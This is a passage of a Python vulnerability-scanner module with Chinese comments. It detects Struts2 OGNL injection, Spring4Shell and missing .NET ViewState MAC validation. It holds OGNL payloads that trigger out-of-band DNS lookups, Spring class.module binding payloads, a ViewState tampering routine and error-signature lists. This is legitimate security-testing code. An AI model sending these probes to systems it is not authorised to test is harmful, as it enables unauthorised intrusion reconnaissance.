            except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
                continue
            if not isinstance(text, str):
                continue
            # 2026-11-08（同一事故族）：签名表里的 java.lang / ognl / struts 都可能
            # 出现在页面模板或 payload 回声里。要求命中不是回声、且基线没有。
            _sig = find_signature_outside_payload(text, self.OGNL_ERROR_PATTERNS, payload)
            if _sig and _sig not in normal_text.lower():
                sig = _sig
                finding = {
                    'url': attack_url,
                    'parameter': param,
                    'payload': payload,
                    'type': 'Struts2 OGNL注入-疑似(报错)',
                    'severity': 'High',
                    'engine_confidence': '中',
                    'confidence': 'medium',
                    'evidence': f'注入 OGNL `{payload}` 后响应出现 `{sig}` 错误特征（基线无）',
                    'recommendation': '升级 Struts2 至最新安全版本',
                }
                return enrich_finding(finding)
        # Z2.2：带内均无回显 → OGNL 静态方法触发 DNS 解析外带（回调即实锤）
        return await _run_oob_scan(
            engine_name=self.name, url=url, param=param, parsed_query=parsed_query, session=session,
            payload_templates=[
                '%{#a=@java.net.InetAddress@getByName("{OBS_DNS}")}',
                '${@java.net.InetAddress@getByName("{OBS_DNS}")}',
            ],
            type_label='Struts2 OGNL 执行',
            evidence_note='注入 OGNL 静态方法触发 DNS 解析后命中 OOB（证明 OGNL 被服务端执行）',
            recommendation='升级 Struts2 至官方安全版本（修复 S2-xxx）',
        )
        return None


# ============================================================
# Spring4ShellEngine（CVE-2022-22965 探测，保守）
# ============================================================
class Spring4ShellEngine(BaseEngine):
    """Spring4Shell / CVE-2022-22965 探测（class.module 参数注入报错指纹，保守判定）"""

    name = "spring4shell"
    description = "Spring4Shell(CVE-2022-22965)探测（class.module 参数报错指纹）"

    priority_params = ["id", "name", "x", "q", "file", "upload"]

    S4S_PAYLOADS = [
        "class.module.classLoader.resources.context.parent.pipeline.first.pattern=vlc",
        "class.module.classLoader.DefaultFilterChainProxy=vlc",
        "class.module.classLoader.resources.context.parent.pipeline.first.suffix=.jsp",
    ]

    # 2026-11-08（70 条报告取证事故·第二刀）：原表含 `invalid character` /
    # `overflow` / `bad request` —— 这三条是**任意 HTTP 服务端**的通用 400 文案，
    # 与 Spring 无关；只要目标偶发一个 400 页就命中，与 payload 无关也能报。
    # 签名表只保留「只有 Spring 参数绑定失败才会出现」的词。
    S4S_ERROR_PATTERNS = [
        "class.module", "requestrejectedexception", "filterchainproxy",
        "classloader",
        # 2026-11-09（12 FN 定性·真误杀修复）：上面四条都是 S4S_PAYLOADS 的字面
        # 组成词；find_signature_outside_payload 在响应未反射完整 payload 时 spans 为空，
        # 会按 base.py 的「sig 属 payload 组成且无 spans ⇒ 跳过」把它们一律吞掉，
        # 连真 Spring 参数绑定异常（Invalid property ... bean class）也一并漏掉。
        # 补的这四条不属于任何 payload，是 Spring BeanWrapper 抛错专有的响应文案。
        "invalid property", "bean class", "org.springframework.beans",
        "illegalstateexception",
    ]

    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        normal_text = self.get_normal_text(normal_resp) or ""
        for payload in self.S4S_PAYLOADS:
            attack_url = build_attack_url(url, param, payload, parsed_query)
            try:
                resp = await async_get(attack_url, session=session, timeout=settings.timeout, no_retry=True)
                if resp is None:
                    continue
                status, text = resp[0], resp[1] or ""
            except Exception as e:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
                self.log_debug(f"Spring4Shell 检测异常 {param}: {e}")
                continue
            if not isinstance(text, str):
                continue
            # 2026-11-08（70 条报告取证事故）：原判据是
            #   if sig in text_lower and sig not in normal_text.lower()
            # 而 S4S_ERROR_PATTERNS 里的 `class.module` 本身就是 payload 的字面前缀
            # ⇒ 目标只要把 query 反射进 <form action>/链接 就 100% 命中，
            # 证明的只是「我把 payload 发出去并看到了它」。实测 16 条全不可复现。
            # 现改为：只在「签名不是 payload 组成部分」且「该次出现不在 payload
            # 反射区间内」时才认，即要求响应里出现的是**服务端真正的解析反馈**。
            _sig = find_signature_outside_payload(text, self.S4S_ERROR_PATTERNS, payload)
            if _sig and _sig not in normal_text.lower():
                finding = {
                    'url': attack_url,
                    'parameter': param,
                    'payload': payload[:60],
                    'type': 'Spring4Shell-疑似(参数解析特征)',
                    'severity': 'High',
                    'engine_confidence': '中',
                    'confidence': 'medium',
                    'evidence': f'注入 `class.module.*` 命名参数后响应出现 `{_sig}` 特征（基线无、且该出现不在 payload 反射区间内）：疑似进入 Spring 参数绑定，建议人工验证是否可写 JSP 实现 RCE',
                    'status_code': status,
                    'recommendation': '升级 Spring Framework 至 >=5.3.18/5.2.20，禁用 class.* 属性绑定',
                }
                return enrich_finding(finding)
        return None


# ============================================================
# ViewStateEngine（.NET ViewState 未启用 MAC 校验）
# ============================================================
class ViewStateEngine(BaseEngine):
    """.NET ViewState MAC 校验缺失检测（scan 型：篡改 __VIEWSTATE 观察回显）"""

    name = "view_state"
    description = ".NET ViewState MAC 校验缺失检测（篡改 __VIEWSTATE 判定）"

    VIEWSTATE_RE = re.compile(r'<input[^>]+name=["\']__VIEWSTATE["\'][^>]*value=["\']([^"\']*)["\']', re.I)
    GENERATOR_RE = re.compile(r'<input[^>]+name=["\']__VIEWSTATEGENERATOR["\'][^>]*value=["\']([^"\']*)["\']', re.I)

    # 2026-11-08（70 条报告取证事故·语义倒置）：这张表里的文案出现，恰恰**证明
    # MAC 校验已启用**（服务端拒绝了篡改后的 ViewState）。原实现把它当成「未启用
    # MAC」并直接报 High —— 方向反了。现改为：命中这些文案 ⇒ 防护已启用 ⇒ 不报。
    # `object reference not set` 已删：.NET 通用空引用，与 ViewState 无关也会命中。
    MAC_REJECT_PATTERNS = [
        "view state mac validation failed",
        "validation of viewstate mac failed",
        "the state information is invalid",
        "unable to validate data",
    ]

    async def scan(self, target: str, session, **kwargs) -> List[Dict]:
        findings: List[Dict] = []
        try:
            resp = await async_get(target, session=session, timeout=settings.timeout, no_retry=True)
            if resp is None:
                return findings
            text = resp[1] or ""
            if not isinstance(text, str) or "__VIEWSTATE" not in text:
                self.log_debug("目标无 __VIEWSTATE 字段，跳过")
                return findings

            m = self.VIEWSTATE_RE.search(text)
            if not m:
                return findings
            original = m.group(1)

            try:
                decoded = base64.b64decode(original, validate=False)
            except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
                decoded = b""
            tampered_bytes = bytearray((decoded or b"\x00" * 16))
            tampered_bytes[len(tampered_bytes) // 2] ^= 0x01
            tampered = base64.b64encode(bytes(tampered_bytes)).decode()
            tampered += "=" * (-len(tampered) % 4)

            post_data = {"__VIEWSTATE": tampered}
            gen = self.GENERATOR_RE.search(text)
            if gen:
                post_data["__VIEWSTATEGENERATOR"] = gen.group(1)

            # 基线：把**原样** ViewState 发回去。没有这条基线，就无法区分
            # 「篡改被接受」与「ViewState 压根没被这个页面使用」（后者也会 200）。
            base_data = dict(post_data)
            base_data["__VIEWSTATE"] = original
            resp_base = await async_post(
                target, data=base_data, session=session, timeout=settings.timeout, no_retry=True,
            )
            base_text = (resp_base[1] or "") if (resp_base is not None and isinstance(resp_base[1], str)) else ""
            base_status = resp_base[0] if resp_base is not None else 0

            resp2 = await async_post(target, data=post_data, session=session, timeout=settings.timeout, no_retry=True)
            if resp2 is None:
                return findings
            status, post_text = resp2[0], resp2[1] or ""  # noqa: F841 - 赋值用于触发副作用或保留调试线索
            if not isinstance(post_text, str):
                return findings
            post_lower = post_text.lower()

            # ① 服务端回显 MAC 拒绝文案 ⇒ MAC **已启用**（这正是我们想要的防护）
            #    ⇒ 明确的负结论，不得报漏洞（原实现报 High，语义倒置）。
            for sig in self.MAC_REJECT_PATTERNS:
                if sig in post_lower:
                    self.log_debug(f"ViewState MAC 已启用（服务端拒绝篡改：{sig}）⇒ 不报")
                    return findings

            # ② 篡改后响应与「原样 ViewState」基线无差异 ⇒ 这个页面根本没消费
            #    ViewState，篡改是否被接受无从判断 ⇒ 前提不足，不报。
            if status == base_status and post_text == base_text:
                self.log_debug("篡改后的响应与原样基线完全一致 ⇒ 页面未消费 ViewState，前提不足，不报")
                return findings

            # ③ 只剩一种可报的形态：篡改被**接受**（2xx）且响应确实变了，且没有
            #    任何拒绝/异常文案。即便如此也证明不了可反序列化 ⇒ 只给 Low + 待人工。
            _reject_hint = any(k in post_lower for k in (
                "exception", "error", "invalid", "failed", "denied", "forbidden",
            ))
            if not (200 <= status < 300) or _reject_hint:
                self.log_debug(f"篡改 ViewState 后未获接受（status={status} reject_hint={_reject_hint}）⇒ 不报")
                return findings
            findings.append({
                'url': target,
                'parameter': '__VIEWSTATE',
                'payload': f'base64 翻转(长度{len(tampered_bytes)})',
                'type': 'ViewState篡改被接受(疑似未启用MAC)',
                'severity': 'Low',
                'engine_confidence': '低',
                'confidence': 'low',
                'evidence': (
                    '篡改 __VIEWSTATE 后服务端仍返回 2xx 且响应与原样基线不同、无任何 MAC/解析拒绝文案',
                    ' —— 仅说明该字段未触发校验拒绝，**不足以证明可反序列化**，需人工用 YSOSerial.Net 验证',
                ),
                'needs_manual': True,
                'recommendation': '启用 ViewState MAC(enableViewStateMac=true + machineKey),或升级 .NET 4.5.2+ 并保留兼容开关',
            })
            return findings
        except Exception as e:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
            logger.debug(f"[{self.name}] ViewState 检测异常: {e}")
        return findings

    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        return None


__all__ = [
    'Log4ShellEngine',
    'FastjsonDeserializationEngine',
    'Struts2OGNLEngine',
    'Spring4ShellEngine',
    'ViewStateEngine',
]